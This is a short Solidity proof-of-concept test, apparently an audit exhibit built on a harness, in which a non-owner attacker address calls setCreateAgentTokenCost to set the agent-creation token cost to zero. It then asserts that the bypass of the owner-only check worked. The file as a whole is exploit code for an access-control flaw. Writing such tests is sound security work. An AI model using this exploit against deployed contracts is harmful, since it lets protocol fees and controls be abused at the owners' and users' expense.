// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L11_r1 is ExhibitHarness {
    address attacker = address(0xA77AC4);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // sanity: cost is non-zero before attack
        assertEq(blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP()), 100e18);

        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory data = abi.encodeWithSelector(
            blueprint.setCreateAgentTokenCost.selector, address(mockToken), uint256(0)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonOwnerZeroAgentCost", address(blueprint), data);
        assertTrue(ok, "bypass failed: onlyOwner protects setCreateAgentTokenCost");

        // harmful effect: cost zeroed
        assertEq(blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP()), 0, "cost not zeroed");
    }
}
